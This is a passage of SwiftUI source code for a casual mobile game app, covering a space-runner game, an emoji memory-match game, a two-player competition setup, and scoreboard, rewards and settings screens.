            invulnerable = false
        }
        
        if lives <= 0 {
            endGame()
        }
    }
    
    func collectItem(_ collectible: Collectible) {
        score += collectible.points
        
        // Special effects for special items
        if collectible.isSpecial {
            // Bonus points and temporary invulnerability
            invulnerable = true
            DispatchQueue.main.asyncAfter(deadline: .now() + 2.0) {
                invulnerable = false
            }
        }
    }
    
    func moveChicken(left: Bool) {
        let moveAmount: CGFloat = 40
        let maxPosition = (gameWidth/2) - (chickenSize/2)
        let minPosition = -(gameWidth/2) + (chickenSize/2)
        
        if left {
            chickenPosition = max(minPosition, chickenPosition - moveAmount)
        } else {
            chickenPosition = min(maxPosition, chickenPosition + moveAmount)
        }
    }
    
    func pauseGame() {
        gameRunning = false
        gameTimer?.invalidate()
        gameTimer = nil
    }
    
    func endGame() {
        gameRunning = false
        gameOver = true
        gameTimer?.invalidate()
        gameTimer = nil
        
        let previousRewardCount = gameManager.unlockedRewards.count
        gameManager.finishGame(score: score, gameType: "Space Runner")
        
        // Check for new rewards
        if gameManager.unlockedRewards.count > previousRewardCount {
            let newReward = gameManager.unlockedRewards.last!
            newRewardText = "You unlocked: \(newReward.name)!"
            showNewReward = true
        }
    }
    
    func resetGame() {
        gameRunning = false
        gameOver = false
        gameTimer?.invalidate()
        gameTimer = nil
        score = 0
        chickenPosition = 0
        obstacles = []
        collectibles = []
        lives = 3
        invulnerable = false
    }
}

struct Obstacle: Identifiable {
    let id = UUID()
    var x: CGFloat
    var y: CGFloat
    let emoji: String
}

struct Collectible: Identifiable {
    let id = UUID()
    var x: CGFloat
    var y: CGFloat
    let emoji: String
    let points: Int
    let isSpecial: Bool
}

struct GameOverView: View {
    let score: Int
    let level: Int
    let isNewRecord: Bool
    let onPlayAgain: () -> Void
    let onMainMenu: () -> Void
    
    var body: some View {
        VStack(spacing: 20) {
            Text("🏁 Game Over! 🏁")
                .font(.title)
                .fontWeight(.bold)
                .foregroundColor(.barnRed)
            
            VStack(spacing: 8) {
                Text("Final Score: \(score)")
                    .font(.title2)
                    .foregroundColor(.deepBrown)
                
                Text("Level Reached: \(level)")
                    .font(.subheadline)
                    .foregroundColor(.leafGreen)
                
                if isNewRecord {
                    Text("🎉 NEW RECORD! 🎉")
                        .font(.headline)
                        .foregroundColor(.barnRed)
                        .padding(.horizontal, 12)
                        .padding(.vertical, 6)
                        .background(
                            RoundedRectangle(cornerRadius: 8)
                                .fill(Color.barnRed.opacity(0.2))
                        )
                }
            }
            .padding()
            .background(
                RoundedRectangle(cornerRadius: 15)
                    .fill(Color.white.opacity(0.9))
                    .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
            )
            
            HStack(spacing: 20) {
                Button("Play Again") {
                    onPlayAgain()
                }
                .font(.headline)
                .foregroundColor(.white)
                .padding(.horizontal, 20)
                .padding(.vertical, 12)
                .background(
                    RoundedRectangle(cornerRadius: 15)
                        .fill(Color.leafGreen)
                        .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                )
                
                Button("Main Menu") {
                    onMainMenu()
                }
                .font(.headline)
                .foregroundColor(.white)
                .padding(.horizontal, 20)
                .padding(.vertical, 12)
                .background(
                    RoundedRectangle(cornerRadius: 15)
                        .fill(Color.barnRed)
                        .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                )
            }
        }
        .padding()
    }
}

// MARK: - Galaxy Match Game Screen
struct GalaxyMatchScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var cards: [MatchCard] = []
    @State private var flippedCards: [Int] = []
    @State private var matchedPairs: Set<String> = []
    @State private var score = 0
    @State private var moves = 0
    @State private var timeRemaining = 60
    @State private var gameRunning = false
    @State private var gameOver = false
    @State private var gameTimer: Timer?
    @State private var showNewReward = false
    @State private var newRewardText = ""
    
    let cardEmojis = ["🚀", "🛸", "🌌", "⭐", "🌟", "💫", "🌠", "🔮"]
    let gridColumns = [
        GridItem(.flexible()),
        GridItem(.flexible()),
        GridItem(.flexible()),
        GridItem(.flexible())
    ]
    
    var progressPercentage: Int {
        Int((Double(matchedPairs.count) / Double(cardEmojis.count)) * 100)
    }
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                headerView
                    .background(gameBackground)
                
                // Scrollable Content
                ScrollView {
                    VStack(spacing: 20) {
                        gameStatsView
                        gameContentView
                        Spacer(minLength: 50)
                    }
                    .frame(minWidth: geometry.size.width)
                }
            }
        }
        .background(gameBackground)
        .alert("New Reward Unlocked!", isPresented: $showNewReward) {
            Button("Awesome!") { }
        } message: {
            Text(newRewardText)
        }
    }
    
    private var headerView: some View {
        HStack {
            Button("← Back") {
                endGame()
                gameManager.currentScreen = .gameMenu
            }
            .foregroundColor(.deepBrown)
            .font(.headline)
            
            Spacer()
            
            VStack {
                        Text("🛸 Galaxy Match 🛸")
                            .font(.title2)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                
                if gameManager.isCompetitionMode {
                    Text("\(gameManager.getCurrentPlayerName())")
                        .font(.subheadline)
                        .foregroundColor(.barnRed)
                }
            }
            
            Spacer()
            
            VStack(alignment: .trailing) {
                Text("Score: \(score)")
                    .font(.headline)
                    .foregroundColor(.leafGreen)
                Text("Moves: \(moves)")
                    .font(.caption)
                    .foregroundColor(.deepBrown)
            }
        }
        .padding()
    }
    
    private var gameStatsView: some View {
        HStack(spacing: 30) {
            VStack {
                Text("\(timeRemaining)")
                    .font(.title)
                    .fontWeight(.bold)
                    .foregroundColor(timeRemaining <= 10 ? .barnRed : .skyBlue)
                Text("Time Left")
                    .font(.caption)
                    .foregroundColor(.deepBrown)
            }
            
            VStack {
                Text("\(matchedPairs.count)/\(cardEmojis.count)")
                    .font(.title)
                    .fontWeight(.bold)
                    .foregroundColor(.leafGreen)
                Text("Pairs Found")
                    .font(.caption)
                    .foregroundColor(.deepBrown)
            }
            
            VStack {
                Text("\(progressPercentage)%")
                    .font(.title)
                    .fontWeight(.bold)
                    .foregroundColor(.barnRed)
                Text("Progress")
                    .font(.caption)
                    .foregroundColor(.deepBrown)
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 15)
                .fill(Color.white.opacity(0.8))
                .shadow(color: Color.black.opacity(0.1), radius: 3, x: 0, y: 2)
        )
        .padding(.horizontal)
    }
    
    private var gameContentView: some View {
        Group {
            if !gameRunning && !gameOver {
                startGameView
            } else if gameRunning {
                activeGameView
            } else if gameOver {
                gameOverView
            }
        }
    }
    
    private var startGameView: some View {
        VStack(spacing: 15) {
                        Text("Find matching space objects!")
                            .font(.body)
                            .foregroundColor(.deepBrown.opacity(0.7))
            
            Button("Start Game") {
                startGame()
            }
            .font(.title2.bold())
            .foregroundColor(.white)
            .padding(.horizontal, 40)
            .padding(.vertical, 12)
            .background(
                RoundedRectangle(cornerRadius: 20)
                    .fill(Color.skyBlue)
                    .shadow(color: Color.black.opacity(0.2), radius: 5, x: 0, y: 3)
            )
        }
    }
    
    private var activeGameView: some View {
        VStack(spacing: 20) {
            LazyVGrid(columns: gridColumns, spacing: 10) {
                ForEach(Array(cards.enumerated()), id: \.element.id) { index, card in
                    MatchCardView(
                        card: card,
                        isFlipped: flippedCards.contains(index) || matchedPairs.contains(card.emoji),
                        onTap: {
                            cardTapped(at: index)
                        }
                    )
                }
            }
            .padding()
            
            Button("Pause") {
                pauseGame()
            }
            .font(.headline)
            .foregroundColor(.white)
            .padding(.horizontal, 20)
            .padding(.vertical, 8)
            .background(
                RoundedRectangle(cornerRadius: 12)
                    .fill(Color.deepBrown)
            )
        }
    }
    
    private var gameOverView: some View {
        MatchGameOverView(
            score: score,
            moves: moves,
            timeBonus: timeRemaining * 10,
            onPlayAgain: {
                resetGame()
                startGame()
            },
            onMainMenu: {
                resetGame()
                gameManager.currentScreen = .gameMenu
            }
        )
    }
    
    private var gameBackground: some View {
        LinearGradient(
            gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
            startPoint: .topLeading,
            endPoint: .bottomTrailing
        )
    }
    
    func startGame() {
        gameRunning = true
        gameOver = false
        score = 0
        moves = 0
        timeRemaining = 60
        matchedPairs = []
        flippedCards = []
        setupCards()
        
        gameTimer = Timer.scheduledTimer(withTimeInterval: 1.0, repeats: true) { timer in
            if !gameRunning {
                timer.invalidate()
                return
            }
            
            timeRemaining -= 1
            if timeRemaining <= 0 {
                endGame()
            }
        }
    }
    
    func setupCards() {
        var cardArray: [MatchCard] = []
        
        for emoji in cardEmojis {
            cardArray.append(MatchCard(emoji: emoji))
            cardArray.append(MatchCard(emoji: emoji))
        }
        
        cards = cardArray.shuffled()
    }
    
    func cardTapped(at index: Int) {
        guard gameRunning && !flippedCards.contains(index) && 
              !matchedPairs.contains(cards[index].emoji) && 
              flippedCards.count < 2 else { return }
        
        flippedCards.append(index)
        
        if flippedCards.count == 2 {
            moves += 1
            checkForMatch()
        }
    }
    
    func checkForMatch() {
        let firstIndex = flippedCards[0]
        let secondIndex = flippedCards[1]
        
        if cards[firstIndex].emoji == cards[secondIndex].emoji {
            // Match found!
            matchedPairs.insert(cards[firstIndex].emoji)
            score += 100 + (timeRemaining * 2)
            flippedCards = []
            
            // Check win condition
            if matchedPairs.count == cardEmojis.count {
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) {
                    endGame()
                }
            }
        } else {
            // No match, flip back after delay
            DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) {
                flippedCards = []
            }
        }
    }
    
    func pauseGame() {
        gameRunning = false
        gameTimer?.invalidate()
        gameTimer = nil
    }
    
    func endGame() {
        gameRunning = false
        gameOver = true
        gameTimer?.invalidate()
        gameTimer = nil
        
        let finalScore = score + (timeRemaining * 10)
        score = finalScore
        
        let previousRewardCount = gameManager.unlockedRewards.count
        gameManager.finishGame(score: finalScore, gameType: "Galaxy Match")
        
        if gameManager.unlockedRewards.count > previousRewardCount {
            let newReward = gameManager.unlockedRewards.last!
            newRewardText = "You unlocked: \(newReward.name)!"
            showNewReward = true
        }
    }
    
    func resetGame() {
        gameRunning = false
        gameOver = false
        gameTimer?.invalidate()
        gameTimer = nil
        score = 0
        moves = 0
        timeRemaining = 60
        matchedPairs = []
        flippedCards = []
        cards = []
    }
}

struct MatchCard: Identifiable {
    let id = UUID()
    let emoji: String
}

struct MatchCardView: View {
    let card: MatchCard
    let isFlipped: Bool
    let onTap: () -> Void
    
    var body: some View {
        Button(action: onTap) {
            RoundedRectangle(cornerRadius: 12)
                .fill(isFlipped ? Color.farmBeige : Color.skyBlue)
                .frame(height: 80)
                .overlay(
                    Text(isFlipped ? card.emoji : "?")
                        .font(.system(size: 30))
                        .foregroundColor(isFlipped ? .deepBrown : .white)
                )
                .overlay(
                    RoundedRectangle(cornerRadius: 12)
                        .stroke(Color.deepBrown, lineWidth: 2)
                )
                .scaleEffect(isFlipped ? 1.0 : 0.95)
                .animation(.spring(response: 0.3, dampingFraction: 0.7), value: isFlipped)
        }
        .disabled(isFlipped)
    }
}

struct MatchGameOverView: View {
    let score: Int
    let moves: Int
    let timeBonus: Int
    let onPlayAgain: () -> Void
    let onMainMenu: () -> Void
    
    var body: some View {
        VStack(spacing: 20) {
            Text("🎉 Game Complete! 🎉")
                .font(.title)
                .fontWeight(.bold)
                .foregroundColor(.leafGreen)
            
            VStack(spacing: 12) {
                HStack {
                    Text("Base Score:")
                    Spacer()
                    Text("\(score - timeBonus)")
                        .fontWeight(.bold)
                }
                
                HStack {
                    Text("Time Bonus:")
                    Spacer()
                    Text("+\(timeBonus)")
                        .fontWeight(.bold)
                        .foregroundColor(.skyBlue)
                }
                
                Divider()
                
                HStack {
                    Text("Total Score:")
                    Spacer()
                    Text("\(score)")
                        .font(.title2)
                        .fontWeight(.bold)
                        .foregroundColor(.leafGreen)
                }
                
                HStack {
                    Text("Moves Used:")
                    Spacer()
                    Text("\(moves)")
                        .fontWeight(.bold)
                        .foregroundColor(.deepBrown)
                }
            }
            .padding()
            .background(
                RoundedRectangle(cornerRadius: 15)
                    .fill(Color.white.opacity(0.9))
                    .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
            )
            
            HStack(spacing: 20) {
                Button("Play Again") {
                    onPlayAgain()
                }
                .font(.headline)
                .foregroundColor(.white)
                .padding(.horizontal, 20)
                .padding(.vertical, 12)
                .background(
                    RoundedRectangle(cornerRadius: 15)
                        .fill(Color.leafGreen)
                        .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                )
                
                Button("Main Menu") {
                    onMainMenu()
                }
                .font(.headline)
                .foregroundColor(.white)
                .padding(.horizontal, 20)
                .padding(.vertical, 12)
                .background(
                    RoundedRectangle(cornerRadius: 15)
                        .fill(Color.barnRed)
                        .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                )
            }
        }
        .padding()
    }
}

// MARK: - Competition Setup Screen
struct CompetitionSetupScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var player1Name = ""
    @State private var player2Name = ""
    @State private var selectedRounds = 3
    @State private var showingNameAlert = false
    
    let roundOptions = [1, 3, 5, 7]
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                VStack(spacing: 20) {
                    HStack {
                        Button("← Back") {
                            gameManager.currentScreen = .main
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        Text("⚔️ Competition Setup")
                            .font(.largeTitle)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                            .multilineTextAlignment(.center)
                            .lineLimit(1)
                            .minimumScaleFactor(0.6)
                        
                        Spacer()
                        
                        Text("")
                            .font(.headline)
                    }
                    .padding()
                }
                .background(
                    LinearGradient(
                        gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                        startPoint: .topLeading,
                        endPoint: .bottomTrailing
                    )
                )
                
                // Scrollable Content
                ScrollView {
                    
                    VStack(spacing: 25) {
                        // Player Names
                        VStack(spacing: 20) {
                            Text("Enter Player Names")
                                .font(.title2)
                                .fontWeight(.bold)
                                .foregroundColor(.deepBrown)
                            
                            VStack(spacing: 15) {
                                VStack(alignment: .leading, spacing: 8) {
                                    Text("Player 1")
                                        .font(.headline)
                                        .foregroundColor(.barnRed)
                                    TextField("Enter name", text: $player1Name)
                                        .textFieldStyle(RoundedBorderTextFieldStyle())
                                        .font(.body)
                                }
                                
                                VStack(alignment: .leading, spacing: 8) {
                                    Text("Player 2")
                                        .font(.headline)
                                        .foregroundColor(.skyBlue)
                                    TextField("Enter name", text: $player2Name)
                                        .textFieldStyle(RoundedBorderTextFieldStyle())
                                        .font(.body)
                                }
                            }
                        }
                        .padding()
                        .background(
                            RoundedRectangle(cornerRadius: 15)
                                .fill(Color.white.opacity(0.8))
                                .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
                        )
                        
                        // Rounds Selection
                        VStack(spacing: 15) {
                            Text("Number of Rounds")
                                .font(.title2)
                                .fontWeight(.bold)
                                .foregroundColor(.deepBrown)
                            
                            HStack(spacing: 15) {
                                ForEach(roundOptions, id: \.self) { rounds in
                                    Button("\(rounds)") {
                                        selectedRounds = rounds
                                    }
                                    .font(.headline)
                                    .foregroundColor(selectedRounds == rounds ? .white : .deepBrown)
                                    .padding(.horizontal, 20)
                                    .padding(.vertical, 10)
                                    .background(
                                        RoundedRectangle(cornerRadius: 12)
                                            .fill(selectedRounds == rounds ? Color.leafGreen : Color.white.opacity(0.8))
                                            .overlay(
                                                RoundedRectangle(cornerRadius: 12)
                                                    .stroke(Color.leafGreen, lineWidth: 2)
                                            )
                                    )
                                }
                            }
                        }
                        .padding()
                        .background(
                            RoundedRectangle(cornerRadius: 15)
                                .fill(Color.white.opacity(0.8))
                                .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
                        )
                        
                        // Start Competition Button
                        Button("Start Competition") {
                            if player1Name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty ||
                               player2Name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
                                showingNameAlert = true
                            } else {
                                gameManager.startCompetition(
                                    player1: player1Name.trimmingCharacters(in: .whitespacesAndNewlines),
                                    player2: player2Name.trimmingCharacters(in: .whitespacesAndNewlines),
                                    rounds: selectedRounds
                                )
                            }
                        }
                        .font(.title2.bold())
                        .foregroundColor(.white)
                        .padding(.horizontal, 40)
                        .padding(.vertical, 15)
                        .background(
                            RoundedRectangle(cornerRadius: 20)
                                .fill(Color.barnRed)
                                .shadow(color: Color.black.opacity(0.2), radius: 8, x: 0, y: 4)
                        )
                        .disabled(player1Name.isEmpty || player2Name.isEmpty)
                        .opacity(player1Name.isEmpty || player2Name.isEmpty ? 0.6 : 1.0)
                    }
                    .padding(.horizontal)
                    
                    Spacer(minLength: 50)
                }
                .frame(minWidth: geometry.size.width)
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .alert("Missing Names", isPresented: $showingNameAlert) {
            Button("OK") { }
        } message: {
            Text("Please enter names for both players.")
        }
    }
}

// MARK: - Scoreboard Screen
struct ScoreBoardScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var selectedGameType = "All"
    
    let gameTypes = ["All", "Space Runner", "Galaxy Match"]
    
    var filteredScores: [PlayerScore] {
        if selectedGameType == "All" {
            return gameManager.allScores.sorted { $0.score > $1.score }
        } else {
            return gameManager.allScores
                .filter { $0.gameType == selectedGameType }
                .sorted { $0.score > $1.score }
        }
    }
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                VStack(spacing: 20) {
                    HStack {
                        Button("← Back") {
                            gameManager.currentScreen = .main
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        Text("📊 Scoreboard")
                            .font(.largeTitle)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                            .lineLimit(1)
                            .minimumScaleFactor(0.7)
                        
                        Spacer()
                        
                        Button("Clear") {
                            gameManager.allScores = []
                            gameManager.saveData()
                        }
                        .foregroundColor(.barnRed)
                        .font(.headline)
                    }
                    .padding()
                    
                    // Filter Buttons
                    HStack(spacing: 10) {
                        ForEach(gameTypes, id: \.self) { gameType in
                            Button(gameType) {
                                selectedGameType = gameType
                            }
                            .font(.subheadline)
                            .foregroundColor(selectedGameType == gameType ? .white : .deepBrown)
                            .padding(.horizontal, 12)
                            .padding(.vertical, 8)
                            .background(
                                RoundedRectangle(cornerRadius: 10)
                                    .fill(selectedGameType == gameType ? Color.skyBlue : Color.white.opacity(0.8))
                                    .overlay(
                                        RoundedRectangle(cornerRadius: 10)
                                            .stroke(Color.skyBlue, lineWidth: 1)
                                    )
                            )
                        }
                    }
                    .padding(.horizontal)
                }
                .background(
                    LinearGradient(
                        gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                        startPoint: .topLeading,
                        endPoint: .bottomTrailing
                    )
                )
                
                // Scrollable Content
                ScrollView {
                    
                    if filteredScores.isEmpty {
                        VStack(spacing: 20) {
                            Text("🏆")
                                .font(.system(size: 80))
                            Text("No scores yet!")
                                .font(.title2)
                                .foregroundColor(.deepBrown.opacity(0.7))
                            Text("Play some games to see your scores here.")
                                .font(.body)
                                .foregroundColor(.deepBrown.opacity(0.5))
                                .multilineTextAlignment(.center)
                        }
                        .padding()
                    } else {
                        LazyVStack(spacing: 12) {
                            ForEach(Array(filteredScores.prefix(20).enumerated()), id: \.element.id) { index, score in
                                ScoreRowView(score: score, rank: index + 1)
                            }
                        }
                        .padding(.horizontal)
                    }
                    
                    Spacer(minLength: 50)
                }
                .frame(minWidth: geometry.size.width)
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
    }
}

struct ScoreRowView: View {
    let score: PlayerScore
    let rank: Int
    
    var rankEmoji: String {
        switch rank {
        case 1: return "🥇"
        case 2: return "🥈"
        case 3: return "🥉"
        default: return "\(rank)"
        }
    }
    
    var gameEmoji: String {
        switch score.gameType {
        case "Space Runner": return "🚀"
        case "Galaxy Match": return "🛸"
        case "Chicken Run": return "🚀" // Legacy support
        case "Memory Match": return "🛸" // Legacy support
        case "Galaxy Memory": return "🛸" // Legacy support
        default: return "🎮"
        }
    }
    
    var body: some View {
        HStack(spacing: 15) {
            // Rank
            Text(rankEmoji)
                .font(.title2)
                .frame(width: 40)
            
            // Game Type
            Text(gameEmoji)
                .font(.title3)
            
            // Player Info
            VStack(alignment: .leading, spacing: 4) {
                Text(score.playerName)
                    .font(.headline)
                    .foregroundColor(.deepBrown)
                    .lineLimit(1)
                    .minimumScaleFactor(0.8)
                
                HStack {
                    Text(score.gameType)
                        .font(.caption)
                        .foregroundColor(.skyBlue)
                    
                    Text("Level \(score.level)")
                        .font(.caption)
                        .foregroundColor(.leafGreen)
                }
            }
            
            Spacer()
            
            // Score
            Text("\(score.score)")
                .font(.title2)
                .fontWeight(.bold)
                .foregroundColor(.barnRed)
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(rank <= 3 ? Color.yellow.opacity(0.2) : Color.white.opacity(0.8))
                .overlay(
                    RoundedRectangle(cornerRadius: 12)
                        .stroke(rank <= 3 ? Color.yellow : Color.gray.opacity(0.3), lineWidth: rank <= 3 ? 2 : 1)
                )
        )
    }
}

// MARK: - Rewards Screen
struct RewardsScreen: View {
    @ObservedObject var gameManager: GameManager
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                VStack(spacing: 20) {
                    HStack {
                        Button("← Back") {
                            gameManager.currentScreen = .main
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        Text("Rewards")
                            .font(.largeTitle)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                        
                        Spacer()
                        
                        Text("") // Spacer for centering
                            .font(.headline)
                    }
                    .padding()
                    
                    // Stats Summary
                    HStack(spacing: 20) {
                        RewardStat(icon: "⚡", count: gameManager.statistics.totalFeathers, label: "Energy")
                        RewardStat(icon: "🔮", count: gameManager.statistics.totalEggs, label: "Crystals")
                        RewardStat(icon: "🏆", count: gameManager.statistics.unlockedStickers.count, label: "Badges")
                    }
                    .padding(.horizontal)
                }
                .background(
                    LinearGradient(
                        gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                        startPoint: .topLeading,
                        endPoint: .bottomTrailing
                    )
                )
                
                // Scrollable Content
                ScrollView {
                    VStack(spacing: 20) {
                        Spacer(minLength: 20)
                        
                        // Rewards Grid
                        LazyVGrid(columns: [
                            GridItem(.flexible()),
                            GridItem(.flexible())
                        ], spacing: 15) {
                            ForEach(Reward.allRewards, id: \.name) { reward in
                                RewardCard(
                                    reward: reward,
                                    isUnlocked: gameManager.unlockedRewards.contains { $0.name == reward.name },
                                    currentScore: gameManager.statistics.bestScore,
                                    gamesPlayed: gameManager.statistics.gamesPlayed
                                )
                            }
                        }
                        .padding()
                        
                        Spacer(minLength: 50)
                    }
                    .frame(minWidth: geometry.size.width)
                }
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
    }
}

struct RewardStat: View {
    let icon: String
    let count: Int
    let label: String
    
    var body: some View {
        VStack(spacing: 8) {
            Text(icon)
                .font(.largeTitle)
            Text("\(count)")
                .font(.title2)
                .fontWeight(.bold)
                .foregroundColor(.deepBrown)
            Text(label)
                .font(.caption)
                .foregroundColor(.deepBrown.opacity(0.7))
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color.white.opacity(0.8))
                .shadow(color: Color.black.opacity(0.1), radius: 3, x: 0, y: 2)
        )
    }
}

struct RewardCard: View {
    let reward: Reward
    let isUnlocked: Bool
    let currentScore: Int
    let gamesPlayed: Int
    @State private var animateUnlock = false
    
    var rewardIcon: String {
        switch reward.type {
        case .feather: return "🪶"
        case .egg: return "🥚"
        case .sticker: return "🏆"
        }
    }
    
    var progressText: String {
        switch reward.type {
        case .feather, .egg:
            return "Score \(currentScore)/\(reward.requiredScore)"
        case .sticker:
            if reward.requiredScore <= 20 { // Games-based rewards
                return "Games \(gamesPlayed)/\(reward.requiredScore)"
            } else { // Score-based rewards
                return "Score \(currentScore)/\(reward.requiredScore)"
            }
        }
    }
    
    var body: some View {
        VStack(spacing: 12) {
            Text(rewardIcon)
                .font(.system(size: 40))
                .opacity(isUnlocked ? 1.0 : 0.3)
                .scaleEffect(animateUnlock ? 1.2 : 1.0)
                .animation(.spring(response: 0.6, dampingFraction: 0.8), value: animateUnlock)
            
            Text(reward.name)
                .font(.headline)
                .fontWeight(.semibold)
                .foregroundColor(isUnlocked ? .deepBrown : .gray)
                .multilineTextAlignment(.center)
                .lineLimit(2)
            
            Text(reward.description)
                .font(.caption)
                .foregroundColor(isUnlocked ? .deepBrown.opacity(0.7) : .gray.opacity(0.7))
                .multilineTextAlignment(.center)
                .lineLimit(3)
            
            if !isUnlocked {
                Text(progressText)
                    .font(.caption2)
                    .foregroundColor(.gray)
                    .padding(.horizontal, 8)
                    .padding(.vertical, 4)
                    .background(
                        RoundedRectangle(cornerRadius: 8)
                            .fill(Color.gray.opacity(0.2))
                    )
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 15)
                .fill(isUnlocked ? Color.white : Color.gray.opacity(0.1))
                .overlay(
                    RoundedRectangle(cornerRadius: 15)
                        .stroke(isUnlocked ? Color.leafGreen : Color.gray.opacity(0.3), lineWidth: 2)
                )
                .shadow(color: Color.black.opacity(isUnlocked ? 0.2 : 0.1), radius: 5, x: 0, y: 3)
        )
        .onChange(of: isUnlocked) { unlocked in
            if unlocked {
                animateUnlock = true
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.6) {
                    animateUnlock = false
                }
            }
        }
    }
}

// MARK: - Settings Screen
struct SettingsScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var showResetAlert = false
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                VStack(spacing: 20) {
                    HStack {
                        Button("← Back") {
                            gameManager.currentScreen = .main
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        Text("Settings")
                            .font(.largeTitle)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                        
                        Spacer()
                        
                        Text("") // Spacer for centering
                            .font(.headline)
                    }
                    .padding()
                }
                .background(
                    LinearGradient(
                        gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                        startPoint: .topLeading,
                        endPoint: .bottomTrailing
                    )
                )
                
                // Scrollable Content
                ScrollView {
                    
                    // Statistics Section
                    VStack(spacing: 20) {
                        Text("📊 Player Statistics")
                            .font(.title2)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                        
                        VStack(spacing: 15) {
                            StatisticRow(title: "Games Played", value: "\(gameManager.statistics.gamesPlayed)", icon: "🎮")
                            StatisticRow(title: "Best Score", value: "\(gameManager.statistics.bestScore)", icon: "⭐")
                            StatisticRow(title: "Golden Feathers", value: "\(gameManager.statistics.totalFeathers)", icon: "🪶")
                            StatisticRow(title: "Rare Eggs", value: "\(gameManager.statistics.totalEggs)", icon: "🥚")
                            StatisticRow(title: "Funny Stickers", value: "\(gameManager.statistics.unlockedStickers.count)", icon: "🏆")
                        }
                        .padding()
                        .background(
                            RoundedRectangle(cornerRadius: 15)
                                .fill(Color.white.opacity(0.8))
                                .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
                        )
                    }
                    .padding(.horizontal)
                    
                    // Reset Progress Section
                    VStack(spacing: 15) {
                        Text("⚠️ Danger Zone")
                            .font(.title2)
                            .fontWeight(.bold)
                            .foregroundColor(.barnRed)
                        
                        Text("This will permanently delete all your progress, including games played, scores, and unlocked rewards.")
                            .font(.body)
                            .foregroundColor(.deepBrown.opacity(0.7))
                            .multilineTextAlignment(.center)
                            .padding(.horizontal)
                        
                        Button("Reset All Progress") {
                            showResetAlert = true
                        }
                        .font(.headline.weight(.semibold))
                        .foregroundColor(.white)
                        .padding(.horizontal, 30)
                        .padding(.vertical, 12)
                        .background(
                            RoundedRectangle(cornerRadius: 20)
                                .fill(Color.barnRed)
                                .shadow(color: Color.black.opacity(0.2), radius: 5, x: 0, y: 3)
                        )
                    }
                    .padding()
                    .background(
                        RoundedRectangle(cornerRadius: 15)
                            .fill(Color.barnRed.opacity(0.1))
                            .overlay(
                                RoundedRectangle(cornerRadius: 15)
                                    .stroke(Color.barnRed.opacity(0.3), lineWidth: 1)
                            )
                    )
                    .padding(.horizontal)
                    
                    Spacer(minLength: 50)
                }
                .frame(minWidth: geometry.size.width)
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .alert("Reset All Progress", isPresented: $showResetAlert) {
            Button("Cancel", role: .cancel) { }
            Button("Reset", role: .destructive) {
                gameManager.resetProgress()
            }
        } message: {
            Text("Are you sure you want to reset all your progress? This action cannot be undone.")
        }
    }
}

struct StatisticRow: View {
    let title: String
    let value: String
    let icon: String
    
    var body: some View {
        HStack {
            Text(icon)
                .font(.title2)
            
            Text(title)
                .font(.body)
                .foregroundColor(.deepBrown)
            
            Spacer()
            
            Text(value)
                .font(.headline)
                .fontWeight(.bold)
                .foregroundColor(.deepBrown)
        }
        .padding(.horizontal)
    }
}

// MARK: - Main Content View

struct ContentView: View {
    
    @StateObject private var gameManager = GameManager()
